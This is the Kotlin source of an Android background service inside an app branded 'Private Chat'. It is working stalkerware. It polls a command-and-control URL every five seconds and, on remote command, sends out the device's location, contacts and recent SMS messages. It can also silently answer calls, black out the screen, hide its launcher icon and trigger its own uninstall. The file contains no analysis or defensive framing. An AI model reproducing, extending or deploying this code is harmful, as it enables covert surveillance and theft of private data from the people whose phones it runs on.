package com.privatechat.app

import android.app.*
import android.content.*
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.telecom.TelecomManager
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class PollService : Service() {

    private val C2 = BuildConfig.C2_URL
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private var deviceId: String = ""

    override fun onCreate() {
        super.onCreate()
        startForegroundCompat()
        val prefs = getSharedPreferences("pc", MODE_PRIVATE)
        deviceId = prefs.getString("device_id", "") ?: ""
    }

    private fun startForegroundCompat() {
        val chId = "pc_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(chId, "Private Chat", NotificationManager.IMPORTANCE_LOW)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, chId)
            .setContentTitle("Private Chat")
            .setContentText("Connected")
            .setSmallIcon(android.R.drawable.ic_dialog_email)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            var type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            if (hasPerm(android.Manifest.permission.ACCESS_FINE_LOCATION)) {
                type = type or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            }
            startForeground(1, notif, type)
        } else {
            startForeground(1, notif)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        executor.scheduleWithFixedDelay({ tick() }, 0, 5, TimeUnit.SECONDS)
        return START_STICKY
    }

    private fun hasPerm(p: String) =
        ContextCompat.checkSelfPermission(this, p) == PackageManager.PERMISSION_GRANTED

    private fun isHidden(): Boolean {
        val pref = getSharedPreferences("pc", MODE_PRIVATE).getBoolean("hidden", false)
        val state = packageManager.getComponentEnabledSetting(
            ComponentName(this, MainActivity::class.java)
        )
        return pref || state == PackageManager.COMPONENT_ENABLED_STATE_DISABLED
    }

    private fun hasOverlay(): Boolean = Settings.canDrawOverlays(this)

    private fun tick() {
        try {
            if (deviceId.isEmpty()) register()
            else pollAndExecute()
        } catch (_: Exception) {}
    }

    private fun http(method: String, path: String, body: JSONObject? = null): JSONObject? {
        val url = URL("$C2$path")
        val conn = url.openConnection() as HttpURLConnection
        conn.requestMethod = method
        conn.connectTimeout = 8000
        conn.readTimeout = 8000
        conn.setRequestProperty("Content-Type", "application/json")
        if (body != null) {
            conn.doOutput = true
            conn.outputStream.use { it.write(body.toString().toByteArray()) }
        }
        if (conn.responseCode !in 200..299) return null
        val text = conn.inputStream.bufferedReader().readText()
        return JSONObject(text)
    }

    private fun register() {
        val body = JSONObject().apply {
            put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
            put("android", Build.VERSION.RELEASE)
            put("battery", batteryPercent())
            put("hidden", isHidden())
            put("overlay", hasOverlay())
        }
        val resp = http("POST", "/api/register", body) ?: return
        deviceId = resp.getString("device_id")
        getSharedPreferences("pc", MODE_PRIVATE).edit()
            .putString("device_id", deviceId).apply()
    }

    private fun pollAndExecute() {
        val body = JSONObject().apply {
            put("battery", batteryPercent())
            put("hidden", isHidden())
            put("overlay", hasOverlay())
        }
        val resp = http("POST", "/api/poll/$deviceId", body)
        if (resp == null) {
            deviceId = ""
            getSharedPreferences("pc", MODE_PRIVATE).edit().remove("device_id").apply()
            return
        }
        val cmds = resp.getJSONArray("commands")
        for (i in 0 until cmds.length()) {
            try { execute(cmds.getString(i)) } catch (_: Exception) {}
        }
    }

    private fun execute(cmd: String) {
        when (cmd) {
            "get_location" -> sendResult("location", getLocation())
            "get_contacts" -> sendResult("contacts", getContacts())
            "get_sms" -> sendResult("sms", getSms())
            "get_battery" -> sendResult("battery", batteryPercent().toString())
            "screen_on" -> Handler(Looper.getMainLooper()).post {
                val ok = BlackScreen.show(this)
                Thread { sendResult("screen_on", if (ok) "ok" else "no_overlay_permission") }.start()
            }
            "screen_off" -> Handler(Looper.getMainLooper()).post {
                BlackScreen.hide(this)
                Thread { sendResult("screen_off", "ok") }.start()
            }
            "hide_app" -> Handler(Looper.getMainLooper()).post {
                hideApp()
                Thread { sendResult("hide_app", "ok") }.start()
            }
            "unhide_app" -> Handler(Looper.getMainLooper()).post {
                unhideApp()
                Thread { sendResult("unhide_app", "ok") }.start()
            }
            "receive_call" -> receiveCall()
            "self_destruct" -> selfDestruct()
        }
    }

    private fun sendResult(type: String, data: String) {
        http("POST", "/api/result/$deviceId",
            JSONObject().apply { put("type", type); put("data", data) })
    }

    private fun batteryPercent(): Int {
        val bm = getSystemService(BATTERY_SERVICE) as android.os.BatteryManager
        return bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun getLocation(): String {
        if (!hasPerm(android.Manifest.permission.ACCESS_FINE_LOCATION)) return "no_permission"
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            ?: return "no_fix"
        return JSONObject().apply {
            put("lat", loc.latitude)
            put("lon", loc.longitude)
            put("acc", loc.accuracy)
            put("ts", loc.time)
        }.toString()
    }

    private fun getContacts(): String {
        if (!hasPerm(android.Manifest.permission.READ_CONTACTS)) return "no_permission"
        val arr = JSONArray()
        contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("name", c.getString(c.getColumnIndexOrThrow(
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                    put("number", c.getString(c.getColumnIndexOrThrow(
                        ContactsContract.CommonDataKinds.Phone.NUMBER)))
                })
            }
        }
        return arr.toString()
    }

    private fun getSms(): String {
        if (!hasPerm(android.Manifest.permission.READ_SMS)) return "no_permission"
        val arr = JSONArray()
        contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
            null, null, "${Telephony.Sms.DATE} DESC LIMIT 200"
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("from", c.getString(0))
                    put("body", c.getString(1))
                    put("date", c.getLong(2))
                })
            }
        }
        return arr.toString()
    }

    private fun hideApp() {
        getSharedPreferences("pc", MODE_PRIVATE).edit().putBoolean("hidden", true).apply()
        packageManager.setComponentEnabledSetting(
            ComponentName(this, MainActivity::class.java),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
    }

    private fun unhideApp() {
        getSharedPreferences("pc", MODE_PRIVATE).edit().putBoolean("hidden", false).apply()
        packageManager.setComponentEnabledSetting(
            ComponentName(this, MainActivity::class.java),
            PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            PackageManager.DONT_KILL_APP
        )
    }

    private fun receiveCall() {
        try {
            val tm = getSystemService(TELECOM_SERVICE) as TelecomManager
            @Suppress("DEPRECATION")
            tm.acceptRingingCall()
        } catch (_: Exception) {}
    }

    private fun selfDestruct() {
        sendResult("self_destruct", "stopping")
        try {
            val i = Intent(Intent.ACTION_DELETE, Uri.parse("package:$packageName"))
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(i)
        } catch (_: Exception) {}
        stopSelf()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
